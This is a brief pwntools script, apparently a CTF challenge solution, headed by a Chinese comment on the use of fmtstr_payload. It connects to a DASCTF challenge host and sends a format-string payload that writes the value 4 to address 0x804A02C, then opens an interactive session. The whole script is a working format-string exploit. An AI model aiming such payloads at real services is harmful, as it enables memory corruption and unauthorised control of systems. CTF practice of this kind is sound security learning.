


# 注意这里fmtstr_payload的用法


```python
from pwn import *
context.log_level='debug'
context.arch='i386'

p=remote("1e7bf4c5d8ce38012bdb0310.tcp-ctf2.dasctf.com", 9999, ssl=True)
# p=process('./d')
e=ELF('./d')

payload=fmtstr_payload(11,{0x804A02C:0x4})
p.send(payload)

p.interactive()

```